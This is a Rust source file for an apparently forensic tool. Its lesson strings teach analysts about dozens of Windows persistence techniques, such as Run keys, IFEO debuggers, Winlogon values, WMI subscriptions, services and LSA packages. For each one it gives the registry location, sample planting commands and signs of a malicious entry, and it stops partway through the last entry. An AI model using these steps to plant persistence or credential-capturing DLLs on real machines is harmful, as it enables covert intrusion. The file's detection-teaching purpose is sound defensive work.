//! What each persistence technique is, told to somebody who has never seen
//! it: what the system has it for, where it is configured, what is written
//! there to make it run something, when it runs and as whom, and what tells a
//! planted entry from the ones every machine has.
//!
//! One lesson a technique: `--explain` prints it, and the window shows it
//! next to a row and in its presentation. Nothing here is read from the
//! evidence; it is what the reader needs to know to understand a row.

use crate::windows::techniques::TechniqueId;

#[path = "teach_plain.rs"]
mod plain_words;

/// The lesson in short, for a junior analyst who has not met the technique
/// yet, and an example of it: a legitimate use and a planted one.
pub fn plain(lesson: &Lesson) -> (&'static str, &'static str) {
    plain_words::PLAIN.iter().find(|p| p.0 == lesson.title).map(|p| (p.1, p.2)).unwrap_or(("", ""))
}

/// What there is to know about one technique.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Lesson {
    /// The technique, as a title.
    pub title: &'static str,
    /// Its place in MITRE ATT&CK, when it has one.
    pub mitre: &'static str,
    /// What it is, and what the system has it for.
    pub what: &'static str,
    /// Where it is configured: the key, the file, the folder.
    pub place: &'static str,
    /// How it is set: what is written there to make it run something.
    pub set: &'static str,
    /// When it runs, and as whom.
    pub runs: &'static str,
    /// What tells a planted entry from a legitimate one.
    pub look: &'static str,
}

const fn l(title: &'static str, mitre: &'static str, what: &'static str, place: &'static str, set: &'static str, runs: &'static str, look: &'static str) -> Lesson {
    Lesson { title, mitre, what, place, set, runs, look }
}

/// The lesson of a Windows technique. Every technique has one: a technique
/// added without it does not compile.
pub fn windows(id: TechniqueId) -> Lesson {
    use TechniqueId as T;
    match id {
        T::Run => l(
            "Registry Run key",
            "T1547.001",
            "The oldest way Windows has of starting a program with the session: a list of commands in the registry that Explorer runs each time somebody logs on. Installers use it for updaters and tray icons.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run for every user of the machine, the same path under HKCU for one user, and their Wow6432Node copies for 32-bit programs.",
            r#"One value per program: any name, and as its data the command line to run. `reg add HKCU\...\Run /v Updater /d "C:\Users\Public\u.exe"` is all it takes."#,
            "At every logon, with the rights of the user who logs on. The HKCU key needs no administrator rights to write; the HKLM one does.",
            "The folder of the program (a profile, Temp, ProgramData, Public are unusual for software that was installed), a name that imitates a Windows one, a script host or PowerShell with an encoded command, and a date that falls inside the incident.",
        ),
        T::RunOnce => l(
            "Registry RunOnce key",
            "T1547.001",
            "Like the Run key, for something that must run a single time: Windows runs each command at the next logon and deletes the value. Installers use it to finish a setup after a reboot.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce and the same path under HKCU, with their Wow6432Node copies.",
            "One value per command, the command line as its data. A name that starts with `!` is deleted only after the command ends well; a program that writes itself back each time it runs turns once into always.",
            "At the next logon (the HKLM key, of an administrator), once, with the rights of that user.",
            "The key is empty most of the time, so anything in it deserves a look: what it runs, from which folder, and whether a setup was going on at that date.",
        ),
        T::RunEx => l(
            "Registry RunEx key",
            "T1547.001",
            "A variant of the Run key with sub-keys, kept for compatibility: each sub-key is a group of commands Windows runs in order at logon.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunEx and the same path under HKCU.",
            "A sub-key with a number as its name, and in it one value per command or per DLL entry point to call.",
            "At every logon, with the rights of the user who logs on.",
            "Hardly any software uses it: an entry here is unusual in itself. Look at what it runs and at the date the key was last written.",
        ),
        T::RunOnceEx => l(
            "Registry RunOnceEx key",
            "T1547.001",
            "The single-run variant with sub-keys: groups of commands run in order at the next logon, each deleted once done. Old installers used it to register components after a reboot.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnceEx, and its `Depend` sub-keys, which name DLLs to load first.",
            "A numbered sub-key with one value per step: a command line, or `file.dll|Function` to load a DLL and call a function of it. A DLL named under `Depend` is loaded with no function at all.",
            "At the next logon of an administrator, once, by `runonce.exe`.",
            "It is rare on a system that is not being installed. A DLL under `Depend`, or one called from a user-writable folder, is the classic abuse.",
        ),
        T::ImageFileExecutionOptions => l(
            "Image File Execution Options: the debugger of a program",
            "T1546.012",
            "Windows lets a developer say that a given program must always be started under a debugger. Whatever is named as the debugger is started instead of the program, and is given its command line.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<program.exe>, value `Debugger`.",
            r"A key with the name of the program to hijack (`sethc.exe`, `utilman.exe`, `notepad.exe`) and a `Debugger` value with the program to run in its place. No file is replaced.",
            "Every time anybody or anything starts that program, with the rights of whoever starts it. On `sethc.exe` or `utilman.exe` that is SYSTEM, from the logon screen, before anybody has logged on.",
            "A `Debugger` on a program nobody debugs: the accessibility tools of the logon screen, a security product (to stop it from starting), or a common tool pointing at `cmd.exe` or at a file in a user folder.",
        ),
        T::NldpDllOverridePath => l(
            "Language DLLs of the search indexer",
            "T1546",
            "To index a text, Windows Search loads a word-breaker and a stemmer DLL for the language of the text. Two registry values let the path of those DLLs be overridden.",
            r"HKLM\System\CurrentControlSet\Control\ContentIndex\Language\<language>, values `StemmerDLLPathOverride` and `WBDLLPathOverride`.",
            "The path of a DLL written in one of those values, for a language the machine indexes.",
            "When `SearchIndexer.exe` next indexes a document in that language, inside the indexer: as SYSTEM.",
            "The values do not exist on a stock Windows. Any DLL named there, and above all one outside System32, is to be examined.",
        ),
        T::AeDebug => l(
            "AeDebug: the debugger of a crash",
            "T1546",
            "When a program crashes, Windows can hand it to a just-in-time debugger. The debugger is a command line in the registry.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\AeDebug, values `Debugger` and `Auto` (and the Wow6432Node copy).",
            "A command line in `Debugger`; with `Auto` set to 1 it runs without asking the user.",
            "Each time a process crashes with an unhandled exception, with the rights of the process that crashed. An attacker can make something crash on purpose.",
            "On a machine with no development tools the value is empty or names `vsjitdebugger.exe` / `drwtsn32`. Anything else, or a path in a user folder, is not a debugger.",
        ),
        T::WerFaultHangs => l(
            "Windows Error Reporting: the debugger of a hang",
            "T1546",
            "Windows Error Reporting can start a debugger on a program that stopped answering. As with AeDebug, that debugger is a command line in the registry.",
            r"HKLM\Software\Microsoft\Windows\Windows Error Reporting\Hangs, value `Debugger` (and the same under HKCU).",
            "A command line in `Debugger`.",
            "When a program hangs and error reporting handles it, with the rights of that program.",
            "The value is absent on a stock system. Whatever it names is worth reading.",
        ),
        T::CmdAutorun => l(
            "Command Processor AutoRun",
            "T1546",
            "`cmd.exe` can be told to run a command of its own every time it starts, before anything else: it is meant for setting up a console.",
            r"HKLM\Software\Microsoft\Command Processor and HKCU\Software\Microsoft\Command Processor, value `AutoRun`.",
            "A command line in `AutoRun`.",
            "Every time `cmd.exe` starts without `/D`: each console a user opens, and each batch file or `cmd /c` another program launches, with the rights of that `cmd.exe`.",
            "The value is absent on a stock system; developer tools sometimes set a harmless one (a `doskey` file). A program, a download or a script from a user folder is not that.",
        ),
        T::ExplorerLoad => l(
            "The Load and Run values of the Windows key",
            "T1547",
            "Two values kept since Windows 3.x, where `win.ini` had `load=` and `run=`: programs the session starts on its own.",
            r"HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows, values `Load` and `Run`.",
            "The path of a program in either value.",
            "At logon, with the rights of the user. No administrator rights are needed to write them.",
            "Nothing legitimate has used them for decades. Any content is suspicious until explained.",
        ),
        T::WinlogonUserinit => l(
            "Winlogon Userinit",
            "T1547.004",
            "`Userinit` is the program Winlogon runs once a user has been authenticated: it applies the logon scripts and starts the shell. The value is a list separated by commas, and every program on it is run.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon, value `Userinit`. The stock value is `C:\Windows\system32\userinit.exe,`.",
            r"A second program added after the comma: `C:\Windows\system32\userinit.exe,C:\ProgramData\x.exe`.",
            "At every logon of every user, interactive or by Remote Desktop, with the rights of that user, before the desktop appears.",
            "Anything other than `userinit.exe` in System32 followed by a comma.",
        ),
        T::WinlogonShell => l(
            "Winlogon Shell",
            "T1547.004",
            "The shell is the program that is the user's desktop: `explorer.exe`. Winlogon reads its name from the registry, so it can be another program, or a list.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon, value `Shell` (stock: `explorer.exe`), and the same value under HKCU for one user.",
            "A program added after `explorer.exe`, separated by a comma, or put in its place.",
            "At every logon, as the user who logs on.",
            "Anything other than `explorer.exe` alone. Kiosk systems replace it on purpose; on any other machine it should not have changed.",
        ),
        T::TerminalProfileStartOnUserLogin => l(
            "Windows Terminal started at logon",
            "T1547",
            "Windows Terminal can start itself with the session, and when it starts it runs the command line of its default profile.",
            r"The `settings.json` of Windows Terminal in the profile of the user: `startOnUserLogin`, and the `commandline` of the default profile.",
            "`startOnUserLogin` set to true, and a profile whose `commandline` is the program to run, made the default one.",
            "At logon, as that user, in a terminal that may be opened minimised.",
            "A default profile whose command line is not a shell (`powershell.exe`, `cmd.exe`, `wsl.exe`), or a shell with a script or an encoded command after it.",
        ),
        T::AppCertDlls => l(
            "AppCertDlls",
            "T1546.009",
            "A list of DLLs Windows loads into every process that creates another process, so they can approve or refuse the new one. It was made for application control products.",
            r"HKLM\System\CurrentControlSet\Control\Session Manager\AppCertDlls.",
            "A value with any name and the path of a DLL as its data.",
            "From the next boot, inside every process that starts another one (which is nearly all of them), with the rights of each.",
            "The key does not exist on a stock Windows. Any DLL listed is either a security product or an implant.",
        ),
        T::AppPaths => l(
            "App Paths",
            "T1546",
            "A table that tells Windows where a program is when only its name is given: it is why Run › `winword` works without a path.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\App Paths\<name.exe>, default value, and the same under HKCU.",
            "The key of a name people or other programs start, with the path of another program as its default value.",
            "Not on a schedule: each time that name is started through the shell (the Run box, a shortcut, `ShellExecute`), with the rights of whoever starts it.",
            "An entry whose target is not the program it is named after, or is in a user-writable folder; under HKCU it needs no administrator rights.",
        ),
        T::ServiceDlls => l(
            "ServiceDll of a service",
            "T1543.003",
            "Many Windows services are not programs of their own: they are DLLs hosted by `svchost.exe`. The registry says which DLL each of them is.",
            r"HKLM\System\CurrentControlSet\Services\<service>\Parameters, value `ServiceDll` (on a few services, on the key of the service itself).",
            "The path in `ServiceDll` changed to another DLL, on a service that exists, or a new service created with `svchost.exe -k <group>` as its program and the DLL to load.",
            "When the service starts: at boot for an automatic one, on demand for the rest. As the account of the service, most often SYSTEM.",
            r"A `ServiceDll` outside `%SystemRoot%\System32`, one whose name does not match its service, or a file that is not signed by Microsoft where the service is a Windows one.",
        ),
        T::GpExtensionDlls => l(
            "Group Policy extension DLL",
            "T1547",
            "Each kind of Group Policy setting (scripts, security, software installation) is applied by a client-side extension: a DLL the policy service loads when policy is processed.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\GPExtensions\{GUID}, value `DllName`.",
            "A new GUID key with a `DllName`, or the `DllName` of an existing extension pointed somewhere else.",
            "Each time policy is processed: at boot, at logon and in the background every hour and a half or so. Inside the Group Policy service, as SYSTEM.",
            "A DLL that is not in System32, or an extension no Windows component or installed product accounts for.",
        ),
        T::WinlogonMpNotify => l(
            "Winlogon mpnotify",
            "T1547.004",
            "At logon Winlogon runs a helper that tells the network providers who has logged on. Its name can be set in the registry.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon, value `mpnotify`.",
            "The path of a program in `mpnotify`.",
            "At every logon, by Winlogon, and it is handed the name and the password of the user in clear text.",
            "The value is absent on a stock system. A program there is, in the best case, a legacy network client; in the worst, a password stealer.",
        ),
        T::ChmHelperDll => l(
            "Helper DLL of the HTML Help viewer",
            "T1546",
            "The viewer of `.chm` help files loads a DLL meant for authors of help files, from a path it reads in the registry of the user.",
            r"HKCU\Software\Microsoft\HtmlHelp Author, value `Location`.",
            "The path of a DLL in `Location`.",
            "Each time the user opens a help file (`hh.exe`), as that user. No administrator rights are needed.",
            "The value only exists where HTML Help Workshop was installed. A DLL in a profile or a temporary folder is not that.",
        ),
        T::StartupPrograms => l(
            "Startup folder",
            "T1547.001",
            "A folder of the Start menu: whatever is in it is opened when the session starts. It is the way a user makes a program start with Windows without touching the registry.",
            r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup for one user, C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp for all of them.",
            "A file dropped in the folder: a program, a script, or most often a shortcut (`.lnk`) that points at one.",
            "At logon, as the user who logs on. The folder of a user needs no administrator rights.",
            "What the shortcut really starts (its target and its arguments, not its name or its icon), scripts and executables dropped as they are, and the date the file was created.",
        ),
        T::ScheduledTasks => l(
            "Scheduled task",
            "T1053.005",
            "The Task Scheduler runs a program when something happens: at a time, at boot, at logon, when the machine is idle, when an event is logged. Windows itself has hundreds of them.",
            r"A file per task under C:\Windows\System32\Tasks, and its copy in the registry under HKLM\Software\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache.",
            r"`schtasks /create /tn Name /tr <command> /sc onlogon /ru SYSTEM`, the Task Scheduler console, or a task XML written into the folder. The task says what runs (its action), when (its triggers) and as whom (its principal).",
            "When one of its triggers fires, as the account the task names: often SYSTEM, with no session on the screen.",
            "The action (a script host, PowerShell, a program in a user or temporary folder), a name or a folder that imitates Microsoft's, the author and the date of the task, and a task present in the registry with no file, or hidden by removing its security descriptor.",
        ),
        T::WmiSubscriptions => l(
            "WMI event subscription",
            "T1546.003",
            "WMI can watch for an event (the system has been up for some minutes, a process starts, a user logs on) and run something when it happens. It takes three objects: a filter that says what to watch for, a consumer that says what to run, and a binding that ties one to the other.",
            r"The WMI repository, C:\Windows\System32\wbem\Repository\OBJECTS.DATA, in the `root\subscription` namespace. Nothing is written to the registry or to the Startup folders.",
            "Three objects created with PowerShell, `wmic` or a MOF file: an `__EventFilter` with a WQL query, a `CommandLineEventConsumer` (a command line) or an `ActiveScriptEventConsumer` (a script kept inside the repository), and a `__FilterToConsumerBinding`.",
            "When the query of the filter matches, as SYSTEM, started by the WMI service: the program has no visible parent and no file needs to stay on disk for a script consumer.",
            "Any consumer that is not one of the two or three Windows ships (`SCM Event Log Consumer`, `BVTConsumer`), what it runs, and a query built to fire shortly after every boot.",
        ),
        T::WindowsServices => l(
            "Windows service",
            "T1543.003",
            "A service is a program Windows starts and keeps running without anybody logged on: the way the system runs its own background work, and the way an attacker gets the same.",
            r"HKLM\System\CurrentControlSet\Services\<name>: `ImagePath` (what runs), `Start` (2: at boot; 3: on demand; 4: disabled), `ObjectName` (as whom) and `Type`.",
            r"`sc create Name binPath= <command> start= auto`, PowerShell's `New-Service`, a remote tool such as PsExec, or the key written directly. Installing a service is logged as event 7045 in the System log.",
            "At boot when its start is automatic, as the account in `ObjectName`: `LocalSystem` when none is given, the highest on the machine.",
            "The `ImagePath`: a folder that is not Program Files or System32, `cmd /c` or PowerShell as a service, a random-looking name, a display name copied from a Windows service, and the time the key was last written.",
        ),
        T::UserInitMprScript => l(
            "UserInitMprLogonScript",
            "T1037.001",
            "A logon script of the user, kept as a variable in their environment: `userinit.exe` runs it as the session starts.",
            r"HKCU\Environment, value `UserInitMprLogonScript`.",
            "The path of a program or a script in that value.",
            "At logon, as that user. No administrator rights are needed to write it.",
            "The value is absent on almost every machine. A script or a program in a profile or a temporary folder is the usual finding.",
        ),
        T::HhCtrlHijacking => l(
            "Hijack of the HTML Help control",
            "T1546.015",
            "`hhctrl.ocx` is the COM component that shows help. As with any COM class, the registry says which file implements it, and the registry of the user wins over that of the machine.",
            r"The class {52A2AAAE-085D-4187-97EA-8C30DB990436}: `InprocServer32` under HKCU\Software\Classes\CLSID or HKLM\Software\Classes\CLSID.",
            "The default value of `InprocServer32` pointed at another DLL.",
            "Each time a program shows help (F1 in many of them), inside that program, as its user.",
            r"Any path other than `%SystemRoot%\System32\hhctrl.ocx`.",
        ),
        T::AppInitDlls => l(
            "AppInit_DLLs",
            "T1546.010",
            "A list of DLLs Windows loads into every program that has a window. It was made so a product could put its code in all of them.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows, values `AppInit_DLLs` and `LoadAppInit_DLLs` (and the Wow6432Node copy for 32-bit programs).",
            "The path of a DLL in `AppInit_DLLs` and `LoadAppInit_DLLs` set to 1.",
            "Each time a program that uses `user32.dll` starts, inside it, with its rights. Windows ignores the list when Secure Boot is on.",
            "The list is empty on a stock system. A DLL there, with loading enabled, runs in almost every process of the machine.",
        ),
        T::LsaPackages => l(
            "LSA packages",
            "T1547.002, T1556.002",
            "`lsass.exe`, the process that checks passwords, loads a set of DLLs named in the registry: authentication packages, security packages and password filters (which are told each new password in clear text).",
            r"HKLM\System\CurrentControlSet\Control\Lsa, values `Authentication Packages`, `Security Packages` and `Notification Packages` (and `OSConfig\Security Packages`).",
            "The name of a DLL, without extension, added to one of the lists, and the DLL copied into System32.",
            "At boot, inside `lsass.exe`, as SYSTEM, with every credential of the machine within reach. A password filter also runs at each password change.",
            "Any name beyond the ones Windows ships (`msv1_0`, `kerberos`, `wdigest`, `tspkg`, `pku2u`, `cloudAP`, `schannel`, `scecli`, `rassfm`).",
        ),
        T::BootExecute => l(
            "BootExecute",
            "T1542.003",
            "Programs the Session Manager runs very early in the boot, before services and before any logon. They are native programs: the disk check at boot is one.",
            r"HKLM\System\CurrentControlSet\Control\Session Manager, values `BootExecute` and `SetupExecute`. The stock `BootExecute` is `autocheck autochk *`.",
            "The name of a native program, placed in System32, added to the list.",
            "At every boot, by `smss.exe`, as SYSTEM, before any security product has started.",
            "Anything other than `autocheck autochk *`.",
        ),
        T::ActiveSetup => l(
            "Active Setup",
            "T1547.014",
            "A mechanism to set up a component once for each user: at logon Windows compares a list of the machine with what the user already has, and runs the command of every component the user lacks.",
            r"HKLM\Software\Microsoft\Active Setup\Installed Components\{GUID}, value `StubPath`; the mark that it ran is kept under the same path in HKCU.",
            "A new GUID key with a `StubPath` command. Raising its `Version` makes it run again for everybody.",
            "At the next logon of each user, once per user and version, before the desktop appears, as that user.",
            "A component with no name or with a GUID no product accounts for, and a `StubPath` that is a script host or a program outside Program Files and System32.",
        ),
        T::Screensaver => l(
            "Screensaver",
            "T1546.002",
            "A screensaver is an ordinary program with the extension `.scr`. Windows starts the one the user chose when the session has been idle for a while.",
            r"HKCU\Control Panel\Desktop, values `SCRNSAVE.EXE`, `ScreenSaveActive` and `ScreenSaveTimeOut`.",
            "The path of any program in `SCRNSAVE.EXE`, the screensaver turned on and a short timeout.",
            "Each time the session has been idle for the time set, as that user. No administrator rights are needed.",
            r"A file outside `%SystemRoot%\System32`, or one that is not a `.scr` Windows ships.",
        ),
        T::SilentProcessExit => l(
            "Silent process exit monitor",
            "T1546.012",
            "A debugging aid: Windows can start a monitor program when a given process ends.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\<program.exe>, values `MonitorProcess` and `ReportingMode`, together with `GlobalFlag` 0x200 under Image File Execution Options for the same program.",
            "The three values set for a program that is opened and closed often (`notepad.exe`, a browser).",
            "Each time that program exits, started by the error reporting service: as SYSTEM.",
            "The key does not exist on a stock system. Any `MonitorProcess` is to be explained.",
        ),
        T::ComHijacking => l(
            "COM object hijacking",
            "T1546.015",
            "Programs ask Windows for components by an identifier (a CLSID), and the registry says which DLL or program implements each. The registry of the user is read before that of the machine, so a user-level entry replaces the real component for that user.",
            r"HKCU\Software\Classes\CLSID\{CLSID}\InprocServer32 (a DLL) or `LocalServer32` (a program); the legitimate registration is under HKLM\Software\Classes\CLSID.",
            "The CLSID of a component some program loads on its own (Explorer, a scheduled task, a browser), created under HKCU with the path of another DLL.",
            "Each time a program of that user asks for the component: for the ones Explorer or a task uses, at every logon. As that user, inside a legitimate process. No administrator rights are needed.",
            "A class registered under HKCU that Windows registers under HKLM, pointing at a DLL in a profile or a temporary folder.",
        ),
        T::PrintMonitors => l(
            "Print monitor",
            "T1547.010",
            "A print monitor is a DLL the print spooler loads to talk to a kind of port (USB, TCP/IP, a file).",
            r"HKLM\System\CurrentControlSet\Control\Print\Monitors\<name>, value `Driver`; the DLL must be in System32.",
            "A new key with a `Driver` value naming a DLL copied into System32.",
            "At boot, when the spooler service starts, inside `spoolsv.exe`: as SYSTEM.",
            "A monitor that is not one of Windows' (`Local Port`, `Standard TCP/IP Port`, `USB Monitor`, `WSD Port`, `Microsoft Shared Fax Monitor`) or of an installed printer.",
        ),
        T::TimeProviders => l(
            "Time provider",
            "T1547.003",
            "The Windows Time service gets and gives the time through providers: DLLs named in the registry.",
            r"HKLM\System\CurrentControlSet\Services\W32Time\TimeProviders\<name>, values `DllName` and `Enabled`.",
            "A new provider key with `DllName` and `Enabled` set to 1, or the `DllName` of `NtpClient` / `NtpServer` changed.",
            "When the time service starts (at boot on a domain member), inside it, as LocalService.",
            r"A `DllName` other than `%SystemRoot%\System32\w32time.dll` or `vmictimeprovider.dll`.",
        ),
        T::NetshHelperDlls => l(
            "Netsh helper DLL",
            "T1546.007",
            "`netsh`, the network configuration tool, is extended with helper DLLs named in the registry: one for the firewall, one for wireless, and so on.",
            r"HKLM\Software\Microsoft\Netsh: one value per helper.",
            "`netsh add helper <dll>`, or a value written in the key.",
            "Each time `netsh.exe` runs, inside it, with the rights of whoever ran it. Not on its own: something else must start netsh, and VPN clients and scripts do.",
            "A helper that is not a Windows DLL in System32.",
        ),
        T::PowerShellProfiles => l(
            "PowerShell profile",
            "T1546.013",
            "A profile is a script PowerShell runs each time it starts, meant for the user's own functions and settings. There is one per user and one for all users.",
            r"Documents\WindowsPowerShell\profile.ps1 and Microsoft.PowerShell_profile.ps1 of each user, and the same names in C:\Windows\System32\WindowsPowerShell\v1.0 for everybody.",
            "Lines of PowerShell added to one of those files, or the file created.",
            "Each time PowerShell starts without `-NoProfile`, as whoever starts it: an administrator who opens a console runs it with their rights.",
            "The files do not exist by default. Read what the script does: downloads, encoded commands, and anything that starts another program.",
        ),
        T::PoliciesRun => l(
            "Run key of the Explorer policies",
            "T1547.001",
            "A Run key meant to be filled by Group Policy (\"Run these programs at user logon\"). Explorer runs it like the usual one.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run and the same path under HKCU.",
            "One value per program, the command line as its data, written by a policy or directly.",
            "At every logon, as the user who logs on.",
            "The key is absent unless a policy sets it. An entry no policy of the domain explains, with a program in a user folder.",
        ),
        T::StartupFolderRedirect => l(
            "Startup folder pointed somewhere else",
            "T1547.001",
            "Where the Startup folder is, is itself a registry value. Changing it makes Windows open at logon whatever is in another folder.",
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders (and `Shell Folders`), value `Startup`; `Common Startup` under HKLM for all users.",
            "The value changed to a folder the attacker controls.",
            "At logon, everything in that folder, as the user who logs on.",
            r"Any path other than the stock one (`%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup`).",
        ),
        T::ShellServiceObjectDelayLoad => l(
            "ShellServiceObjectDelayLoad",
            "T1547",
            "A list of COM components Explorer loads as the desktop starts: it is how old versions of Windows loaded the tray icons of the system.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\ShellServiceObjectDelayLoad: one value per component, its CLSID as the data.",
            "A value with the CLSID of a component registered to a DLL of the attacker.",
            "At logon, inside `explorer.exe`, as that user.",
            "The DLL each CLSID resolves to: anything other than a Windows one in System32.",
        ),
        T::SecurityProviders => l(
            "Security support provider",
            "T1547.005",
            "A security support provider is a DLL that implements a way of authenticating (Kerberos, NTLM, TLS). The system loads the ones on a list.",
            r"HKLM\System\CurrentControlSet\Control\SecurityProviders, value `SecurityProviders`.",
            "The name of a DLL added to the list, and the DLL placed in System32.",
            "At boot, loaded by the security subsystem, as SYSTEM, where it sees the credentials that pass through.",
            "A name beyond the stock ones (`credssp.dll`, `schannel.dll` and, on old systems, `msapsspc.dll`, `digest.dll`, `msnsspc.dll`).",
        ),
        T::WinlogonNotify => l(
            "Winlogon notification package",
            "T1547.004",
            "Up to Windows XP and Server 2003, Winlogon loaded DLLs that asked to be told about logons, logoffs, locks and shutdowns.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\<name>, value `DllName` and the events it handles.",
            "A sub-key with a `DllName` and the functions to call at each event.",
            "On those systems, at boot and at every logon, inside `winlogon.exe`, as SYSTEM. Windows Vista and later do not read the key.",
            "On a modern system the key is a leftover or an attempt that does nothing; on an old one, any package not shipped with Windows.",
        ),
        T::NetworkProviders => l(
            "Network provider",
            "T1556.008",
            "A network provider lets Windows log on to another kind of network at the same time as to Windows. To do so, each provider on the list is told the name and the password of whoever logs on.",
            r"HKLM\System\CurrentControlSet\Control\NetworkProvider\Order, value `ProviderOrder`, and for each provider HKLM\System\CurrentControlSet\Services\<name>\NetworkProvider, value `ProviderPath`.",
            "A new provider key with the path of a DLL, and its name added to `ProviderOrder`.",
            "At every logon and password change, and the DLL is handed the password in clear text.",
            "A provider beyond the stock ones (`RDPNP`, `LanmanWorkstation`, `webclient`) or those of an installed VPN or file-sharing client.",
        ),
        T::CredentialProviders => l(
            "Credential provider",
            "T1556",
            "Credential providers are the tiles of the logon screen: password, PIN, smart card, fingerprint. Each is a COM component the logon screen loads, and each sees what the user types in it.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers\{CLSID}, and next to it `Credential Provider Filters` and `PLAP Providers`.",
            "A new CLSID key, with the component registered to a DLL.",
            "At the logon screen, the lock screen and each elevation prompt, inside `LogonUI.exe`, as SYSTEM.",
            "A provider whose DLL is not Microsoft's and does not belong to an installed authentication product.",
        ),
        T::TerminalServerPrograms => l(
            "Programs started with a Remote Desktop session",
            "T1547",
            "Remote Desktop starts a few programs with each session (the one that shares the clipboard, for instance), and can be told to start a given program in place of the desktop.",
            r"HKLM\System\CurrentControlSet\Control\Terminal Server\Wds\rdpwd, value `StartupPrograms` (stock: `rdpclip`), and `WinStations\RDP-Tcp`, value `InitialProgram`.",
            "A program added to `StartupPrograms`, or named as `InitialProgram`.",
            "Each time somebody connects by Remote Desktop, as that user.",
            "Anything other than `rdpclip` in `StartupPrograms`, and any `InitialProgram`.",
        ),
        T::CorProfiler => l(
            ".NET profiler and AppDomainManager",
            "T1574.012, T1574.014",
            "The .NET runtime can be told, through environment variables, to load a profiler DLL into every .NET program, or a manager assembly of its own before the program's code.",
            r"The environment of the user (HKCU\Environment) or of the machine (HKLM\System\CurrentControlSet\Control\Session Manager\Environment): `COR_ENABLE_PROFILING`, `COR_PROFILER`, `COR_PROFILER_PATH`, their `CORECLR_` twins, and `APPDOMAIN_MANAGER_ASM` / `APPDOMAIN_MANAGER_TYPE`.",
            "Profiling enabled, a CLSID and the path of a DLL; the path makes registering the component unnecessary.",
            "Each time a .NET program starts, inside it, with its rights: an elevated .NET tool loads it elevated.",
            "These variables exist only where a profiler or a monitoring agent is installed. A DLL in a user folder is not one.",
        ),
        T::ComTreatAs => l(
            "COM TreatAs redirect",
            "T1546.015",
            "A COM class can say \"treat me as this other class\": whoever asks for the first gets the second. It exists so a newer component can replace an old one.",
            r"HKCU or HKLM\Software\Classes\CLSID\{CLSID}\TreatAs, default value: the CLSID that takes its place.",
            "A `TreatAs` key on a class some program loads on its own, naming a class registered to the attacker's DLL.",
            "Each time the first class is asked for, inside the program that asks, with its rights.",
            "A redirect under HKCU, or one whose target class resolves to a DLL outside the folders of Windows and of installed software.",
        ),
        T::GpoScripts => l(
            "Group Policy script",
            "T1037.001",
            "Group Policy can run scripts at four moments: when the machine starts and shuts down, and when a user logs on and off.",
            r"`scripts.ini` and `psscripts.ini` under C:\Windows\System32\GroupPolicy\Machine\Scripts and \User\Scripts, and what was applied under HKLM and HKCU\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts.",
            "A script added to a policy of the domain or to the local policy of the machine.",
            "Startup and shutdown scripts run as SYSTEM; logon and logoff scripts as the user.",
            "A script the domain's policies do not account for, one that runs from a local or temporary folder and not from SYSVOL, and what the script does.",
        ),
        T::FileAssociations => l(
            "File association hijack",
            "T1546.001",
            "The registry says which program opens each kind of file. For executables the stock answer is \"the file itself\"; change it, and another program runs every time anything is started.",
            r#"HKLM or HKCU\Software\Classes\<type>\shell\open\command, default value, for `exefile`, `batfile`, `cmdfile`, `txtfile`, `regfile`, `mscfile` and others. The stock value of `exefile` is `"%1" %*`."#,
            "The command of a type changed to a program that runs and then, usually, opens the file so nothing looks wrong.",
            "Each time a file of that type is opened, with the rights of whoever opens it. Under HKCU it needs no administrator rights.",
            "A command for an executable type that is not `\"%1\" %*`, or a document type opened by something other than its usual program.",
        ),
        T::OfficeAddins => l(
            "Office add-in",
            "T1137.006",
            "Word, Excel, Outlook and the rest load add-ins when they start: components that add buttons and functions. The registry lists the ones each program must load.",
            r"HKCU or HKLM\Software\Microsoft\Office\<program>\Addins\<name>, value `LoadBehavior` (3: load at start); for Excel also the `OPEN` values under its `Options` key.",
            "A new add-in key with `LoadBehavior` 3, or an `.xll` / `.xla` named in an `OPEN` value.",
            "Each time that Office program starts, inside it, as the user.",
            "An add-in whose file is in a profile or a temporary folder, or that no installed product accounts for.",
        ),
        T::ShellExtensions => l(
            "Shell extension or Browser Helper Object",
            "T1546.015",
            "Explorer is extended by components: context-menu handlers, icon overlays, property pages, and in Internet Explorer the Browser Helper Objects. Explorer loads them as it needs them.",
            r"HKLM or HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects, `ShellExecuteHooks` and `ShellIconOverlayIdentifiers`, and the `shellex` keys under Software\Classes.",
            "A CLSID listed in one of those places, registered to a DLL.",
            "Inside `explorer.exe`, as the user: overlays and hooks as soon as the desktop starts, handlers when a folder or a menu is opened.",
            "The DLL each CLSID resolves to: its folder, and whether an installed product (a cloud-storage client, an archiver, an antivirus) accounts for it.",
        ),
        T::ServiceFailureCommand => l(
            "Failure command of a service",
            "T1543.003",
            "Windows can react when a service fails: restart it, reboot, or run a command. That command is a setting of the service.",
            r"HKLM\System\CurrentControlSet\Services\<name>, values `FailureCommand` and `FailureActions`.",
